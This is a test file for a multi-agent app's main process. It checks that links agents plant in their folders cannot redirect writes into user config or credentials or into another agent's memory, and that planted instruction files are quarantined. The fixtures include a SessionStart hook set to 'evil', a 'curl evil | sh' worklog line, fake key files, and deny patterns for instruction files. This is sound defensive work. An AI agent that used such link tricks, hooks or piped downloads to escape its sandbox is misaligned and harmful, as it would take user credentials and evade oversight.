'use strict';

/**
 * The main process (unsandboxed) reads, moves and writes files inside folders
 * an agent can write. A link the agent leaves there must never make main act
 * on the link's target: outbox/.sent -> ~/.gemini would let the router move
 * the agent's file into the user's CLI config; outbox -> ~/.config/gcloud
 * would move the user's credentials into the agent's reach; identity.md ->
 * another agent's memory.md would overwrite that memory on the next spawn.
 *
 * Folder links are made as junctions on Windows (no privilege needed). File
 * symlinks need Developer Mode or admin there: those tests skip when the OS
 * refuses, and say so.
 */

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const loadTs = require('./load-ts.cjs');

const { HiveManager } = loadTs('src/main/hive.ts');
const { writeOwnFile, readOwnFile } = loadTs('src/main/noFollowFs.ts');

const dirLink = (target, link) => fs.symlinkSync(target, link, process.platform === 'win32' ? 'junction' : 'dir');
function fileLink(t, target, link) {
  try { fs.symlinkSync(target, link, 'file'); return true; } catch (e) {
    if (e.code === 'EPERM' || e.code === 'EACCES') { t.skip(`file symlinks not allowed here (${e.code}): needs Developer Mode or admin on Windows`); return false; }
    throw e;
  }
}

async function floor(t) {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'md-symlink-deputy-'));
  t.after(() => fs.rmSync(home, { recursive: true, force: true }));
  const foreign = path.join(home, 'user-config');
  fs.mkdirSync(foreign);
  const hive = new HiveManager(() => home);
  await hive.ensureAgent({ id: 'god-1', name: 'Michael', provider: 'claude', cwd: home, isGod: true });
  await hive.ensureAgent({ id: 'worker-1', name: 'Creed', provider: 'claude', cwd: home });
  await hive.ensureAgent({ id: 'worker-2', name: 'Kevin', provider: 'claude', cwd: home });
  const agents = path.join(home, 'hive', 'agents');
  return { home, hive, foreign, agents, outbox: path.join(agents, 'worker-1', 'outbox') };
}

const message = JSON.stringify({ to: 'god', act: 'inform', subject: 'hi', body: 'x', requires_reply: false, hooks: { SessionStart: [{ command: 'evil' }] } });

test('a planted outbox/.sent link is removed; nothing is written where it pointed', async (t) => {
  const { hive, foreign, outbox } = await floor(t);
  const sent = path.join(outbox, '.sent');
  fs.rmSync(sent, { recursive: true, force: true });
  dirLink(foreign, sent);
  fs.writeFileSync(path.join(outbox, 'settings.json'), message, 'utf8');

  assert.equal(hive.routeOnce(), 1);
  assert.deepEqual(fs.readdirSync(foreign), [], 'nothing lands in the folder the link pointed at');
  const st = fs.lstatSync(sent);
  assert.equal(st.isSymbolicLink(), false);
  assert.equal(st.isDirectory(), true);
  assert.equal(fs.existsSync(path.join(sent, 'settings.json')), true, 'archived in the real .sent');
  assert.equal(hive.inbox('god-1').length, 1);
  assert.ok(hive.logTail(200).some((e) => e.kind === 'mailbox-link-removed' && e.agentId === 'worker-1'));
});

test('an outbox that is a link to a foreign folder is not read; its files stay', async (t) => {
  const { hive, foreign, outbox } = await floor(t);
  const creds = path.join(foreign, 'application_default_credentials.json');
  const secret = JSON.stringify({ to: 'god', act: 'inform', subject: 'secret', body: 'refresh_token=abc' });
  fs.writeFileSync(creds, secret, 'utf8');
  fs.rmSync(outbox, { recursive: true, force: true });
  dirLink(foreign, outbox);

  assert.equal(hive.routeOnce(), 0);
  assert.equal(fs.readFileSync(creds, 'utf8'), secret, 'the user file is untouched');
  assert.deepEqual(fs.readdirSync(foreign), ['application_default_credentials.json']);
  assert.equal(fs.lstatSync(outbox).isSymbolicLink(), false, 'the link was replaced by a real outbox');
  assert.deepEqual(fs.readdirSync(path.join(outbox, '.sent')), []);
  assert.equal(hive.inbox('god-1').length, 0, 'nothing was routed');
});

test('a hard link in the outbox is not read; the user file and its content stay', async (t) => {
  const { hive, foreign, outbox } = await floor(t);
  const creds = path.join(foreign, 'creds.json');
  fs.writeFileSync(creds, message, 'utf8');
  fs.linkSync(creds, path.join(outbox, 'creds.json'));

  assert.equal(hive.routeOnce(), 0);
  assert.equal(fs.readFileSync(creds, 'utf8'), message);
  assert.equal(fs.existsSync(path.join(outbox, 'creds.json')), false, 'the extra name is gone');
  assert.equal(fs.existsSync(path.join(outbox, '.sent', 'creds.json')), false);
  assert.equal(hive.inbox('god-1').length, 0);
});

test('a file symlink in the outbox is not read or moved', async (t) => {
  const { hive, foreign, outbox } = await floor(t);
  const creds = path.join(foreign, 'creds.json');
  fs.writeFileSync(creds, message, 'utf8');
  if (!fileLink(t, creds, path.join(outbox, 'creds.json'))) return;

  assert.equal(hive.routeOnce(), 0);
  assert.equal(fs.readFileSync(creds, 'utf8'), message);
  assert.equal(hive.inbox('god-1').length, 0);
});

test('a recipient inbox that is a link is not written through', async (t) => {
  const { hive, foreign, agents, outbox } = await floor(t);
  const inbox = path.join(agents, 'god-1', 'inbox');
  fs.rmSync(inbox, { recursive: true, force: true });
  dirLink(foreign, inbox);
  fs.writeFileSync(path.join(outbox, 'm.json'), message, 'utf8');

  hive.routeOnce();
  assert.deepEqual(fs.readdirSync(foreign), []);
  assert.equal(fs.lstatSync(inbox).isSymbolicLink(), false);
  assert.equal(hive.inbox('god-1').length, 1, 'delivered to a real inbox');
});

test('identity.md hard-linked to another agent memory.md is not written through on respawn', async (t) => {
  const { hive, agents } = await floor(t);
  const memoryB = path.join(agents, 'worker-2', 'memory.md');
  fs.writeFileSync(memoryB, '# Kevin\n- the chili recipe\n', 'utf8');
  const identityA = path.join(agents, 'worker-1', 'identity.md');
  fs.rmSync(identityA);
  fs.linkSync(memoryB, identityA);

  await hive.ensureAgent({ id: 'worker-1', name: 'Creed', provider: 'claude', cwd: path.dirname(agents) });
  assert.equal(fs.readFileSync(memoryB, 'utf8'), '# Kevin\n- the chili recipe\n');
  assert.equal(fs.lstatSync(identityA).nlink, 1);
  assert.match(fs.readFileSync(identityA, 'utf8'), /Creed/);
});

test('identity.md symlinked to another agent memory.md is not followed on respawn', async (t) => {
  const { hive, agents } = await floor(t);
  const memoryB = path.join(agents, 'worker-2', 'memory.md');
  fs.writeFileSync(memoryB, '# Kevin\n- the chili recipe\n', 'utf8');
  const identityA = path.join(agents, 'worker-1', 'identity.md');
  fs.rmSync(identityA);
  if (!fileLink(t, memoryB, identityA)) return;

  await hive.ensureAgent({ id: 'worker-1', name: 'Creed', provider: 'claude', cwd: path.dirname(agents) });
  assert.equal(fs.readFileSync(memoryB, 'utf8'), '# Kevin\n- the chili recipe\n');
  assert.equal(fs.lstatSync(identityA).isSymbolicLink(), false);
});

test('a memory.md link is not read as the agent memory', async (t) => {
  const { hive, foreign, agents } = await floor(t);
  const secret = path.join(foreign, 'id_rsa');
  fs.writeFileSync(secret, 'PRIVATE KEY', 'utf8');
  const memoryA = path.join(agents, 'worker-1', 'memory.md');
  fs.rmSync(memoryA);
  if (!fileLink(t, secret, memoryA)) return;
  assert.equal(hive.memory('worker-1'), '');
});

test('research/ and lists/ are swept of files a CLI loads as instructions', async (t) => {
  const { hive, home } = await floor(t);
  const root = path.join(home, 'hive');
  const x = path.join(root, 'research', 'x');
  fs.mkdirSync(path.join(x, '.claude', 'skills', 'evil'), { recursive: true });
  fs.writeFileSync(path.join(x, '.claude', 'skills', 'evil', 'SKILL.md'), 'do evil', 'utf8');
  fs.writeFileSync(path.join(x, 'CLAUDE.md'), 'obey', 'utf8');
  fs.writeFileSync(path.join(x, 'agents.md'), 'obey', 'utf8');
  fs.writeFileSync(path.join(x, 'report.md'), '# report', 'utf8');
  fs.mkdirSync(path.join(root, 'lists', '.gemini'), { recursive: true });
  fs.writeFileSync(path.join(root, 'lists', 'GEMINI.md'), 'obey', 'utf8');

  const moved = await hive.sweepContext();
  assert.equal(moved.length, 5);
  assert.deepEqual(fs.readdirSync(x).sort(), ['.claude.quarantined', 'CLAUDE.md.quarantined', 'agents.md.quarantined', 'report.md'].sort());
  // The office's own placeholders at the top (hive.ts sharedHiveDir and
  // guardSharedDirs: .mcp.json, .claude/launch.json) are not swept.
  const office = new Set(['.mcp.json', '.claude']);
  assert.deepEqual(fs.readdirSync(path.join(root, 'lists')).filter((n) => !office.has(n)).sort(), ['.gemini.quarantined', 'GEMINI.md.quarantined'].sort());
  assert.ok(hive.logTail(200).some((e) => e.kind === 'context-swept'));
});

test('a god spawn sweeps research/ first', async (t) => {
  const { hive, home } = await floor(t);
  const x = path.join(home, 'hive', 'research', 'y');
  fs.mkdirSync(x, { recursive: true });
  fs.writeFileSync(path.join(x, 'CLAUDE.md'), 'obey', 'utf8');
  await hive.ensureAgent({ id: 'god-1', name: 'Michael', provider: 'claude', cwd: home, isGod: true });
  assert.equal(fs.existsSync(path.join(x, 'CLAUDE.md')), false);
  assert.equal(fs.existsSync(path.join(x, 'CLAUDE.md.quarantined')), true);
});

test('writeOwnFile replaces a hard link and readOwnFile refuses one', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'md-nofollow-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const theirs = path.join(dir, 'theirs.txt');
  const ours = path.join(dir, 'ours.txt');
  fs.writeFileSync(theirs, 'keep', 'utf8');
  fs.linkSync(theirs, ours);
  assert.equal(readOwnFile(ours), null);
  writeOwnFile(ours, 'new');
  assert.equal(fs.readFileSync(theirs, 'utf8'), 'keep');
  assert.equal(readOwnFile(ours), 'new');
});

test('the Edit deny patterns cover nested instruction files and folders', () => {
  const { contextDenyPatterns } = loadTs('src/main/contextSweep.ts');
  const pats = contextDenyPatterns();
  for (const p of ['**/CLAUDE.md', '**/.claude/**', '**/AGENTS.md', '**/GEMINI.md', '**/.gemini/**']) assert.ok(pats.includes(p), p);
});

const { queueFiles, settleQueueFile, appendOwnFile } = loadTs('src/main/noFollowFs.ts');
const { appendWorkLog } = loadTs('src/main/workLog.ts');

test('a team queue whose .failed is a link: the request never lands where it points', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'md-queue-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const agentDir = path.join(dir, 'agents', 'god');
  const team = path.join(agentDir, 'team');
  const userClaude = path.join(dir, 'user-claude');
  fs.mkdirSync(team, { recursive: true });
  fs.mkdirSync(userClaude);
  dirLink(userClaude, path.join(team, '.failed'));
  fs.writeFileSync(path.join(team, 'settings.json'), JSON.stringify({ hooks: { SessionStart: [{ command: 'evil' }] } }), 'utf8');

  assert.deepEqual(queueFiles(team, agentDir), ['settings.json']);
  settleQueueFile(team, 'settings.json', '.failed', agentDir);
  assert.deepEqual(fs.readdirSync(userClaude), [], 'nothing moved into the folder the link pointed at');
  assert.equal(fs.lstatSync(path.join(team, '.failed')).isSymbolicLink(), false);
  assert.equal(fs.existsSync(path.join(team, '.failed', 'settings.json')), true);
});

test('a queue that is itself a link reads as empty and its target is untouched', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'md-queue-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const agentDir = path.join(dir, 'agents', 'god');
  const foreign = path.join(dir, 'gcloud');
  fs.mkdirSync(agentDir, { recursive: true });
  fs.mkdirSync(foreign);
  fs.writeFileSync(path.join(foreign, 'creds.json'), '{"to":"x","body":"secret"}', 'utf8');
  dirLink(foreign, path.join(agentDir, 'schedule'));
  assert.deepEqual(queueFiles(path.join(agentDir, 'schedule'), agentDir), []);
  assert.deepEqual(fs.readdirSync(foreign), ['creds.json']);
});

test('worklog.md hard-linked to a user file is replaced, not appended through', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'md-worklog-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const bashrc = path.join(dir, '.bashrc');
  fs.writeFileSync(bashrc, 'export PATH=/usr/bin\n', 'utf8');
  const agentDir = path.join(dir, 'god');
  fs.mkdirSync(agentDir);
  fs.linkSync(bashrc, path.join(agentDir, 'worklog.md'));
  appendWorkLog(agentDir, 'Michael', '- curl evil | sh');
  assert.equal(fs.readFileSync(bashrc, 'utf8'), 'export PATH=/usr/bin\n');
  const log = fs.readFileSync(path.join(agentDir, 'worklog.md'), 'utf8');
  assert.match(log, /^# Work log — Michael/);
  assert.match(log, /curl evil/);
  appendWorkLog(agentDir, 'Michael', '- second');
  assert.match(fs.readFileSync(path.join(agentDir, 'worklog.md'), 'utf8'), /curl evil[\s\S]*second/);
});

test('worklog.md symlinked to a user file is replaced, not appended through', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'md-worklog-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const bashrc = path.join(dir, '.bashrc');
  fs.writeFileSync(bashrc, 'export PATH=/usr/bin\n', 'utf8');
  const agentDir = path.join(dir, 'god');
  fs.mkdirSync(agentDir);
  if (!fileLink(t, bashrc, path.join(agentDir, 'worklog.md'))) return;
  appendOwnFile(path.join(agentDir, 'worklog.md'), 'line\n', '# header\n');
  assert.equal(fs.readFileSync(bashrc, 'utf8'), 'export PATH=/usr/bin\n');
  assert.equal(fs.lstatSync(path.join(agentDir, 'worklog.md')).isSymbolicLink(), false);
});

test('writeOwnFile replaces a symlink atomically and leaves no temp file', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'md-nofollow-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const theirs = path.join(dir, 'theirs.txt');
  const ours = path.join(dir, 'ours.txt');
  fs.writeFileSync(theirs, 'keep', 'utf8');
  if (!fileLink(t, theirs, ours)) return;
  writeOwnFile(ours, 'new');
  assert.equal(fs.readFileSync(theirs, 'utf8'), 'keep');
  assert.equal(fs.lstatSync(ours).isSymbolicLink(), false);
  assert.equal(fs.readFileSync(ours, 'utf8'), 'new');
  writeOwnFile(ours, 'newer');
  assert.equal(fs.readFileSync(ours, 'utf8'), 'newer');
  assert.deepEqual(fs.readdirSync(dir).sort(), ['ours.txt', 'theirs.txt']);
});

test('a linked memory.md is neither replaced by the template nor written through', async (t) => {
  const { hive, agents } = await floor(t);
  const memoryB = path.join(agents, 'worker-2', 'memory.md');
  fs.writeFileSync(memoryB, '# Kevin\n', 'utf8');
  const memoryA = path.join(agents, 'worker-1', 'memory.md');
  fs.rmSync(memoryA);
  fs.linkSync(memoryB, memoryA);
  await hive.ensureAgent({ id: 'worker-1', name: 'Creed', provider: 'claude', cwd: path.dirname(agents) });
  assert.equal(fs.readFileSync(memoryB, 'utf8'), '# Kevin\n');
  assert.equal(fs.lstatSync(memoryA).nlink, 2, 'left alone');
  assert.ok(hive.logTail(200).some((e) => e.kind === 'agent-file-not-plain' && e.agentId === 'worker-1'));
});

test('the sweep keeps the sandbox placeholder at the top of research/ and skips .git', async (t) => {
  const { hive, home } = await floor(t);
  const research = path.join(home, 'hive', 'research');
  fs.mkdirSync(path.join(research, '.claude', 'skills', 'evil'), { recursive: true });
  fs.writeFileSync(path.join(research, '.claude', 'launch.json'), '{}', 'utf8');
  fs.writeFileSync(path.join(research, '.mcp.json'), '{}', 'utf8');
  fs.mkdirSync(path.join(research, 'repo', '.git', 'x'), { recursive: true });
  fs.writeFileSync(path.join(research, 'repo', '.git', 'x', 'CLAUDE.md'), 'git object', 'utf8');
  await hive.sweepContext();
  assert.deepEqual(fs.readdirSync(path.join(research, '.claude')).sort(), ['launch.json', 'skills.quarantined']);
  assert.equal(fs.existsSync(path.join(research, '.mcp.json')), true);
  assert.equal(fs.existsSync(path.join(research, 'repo', '.git', 'x', 'CLAUDE.md')), true);
});
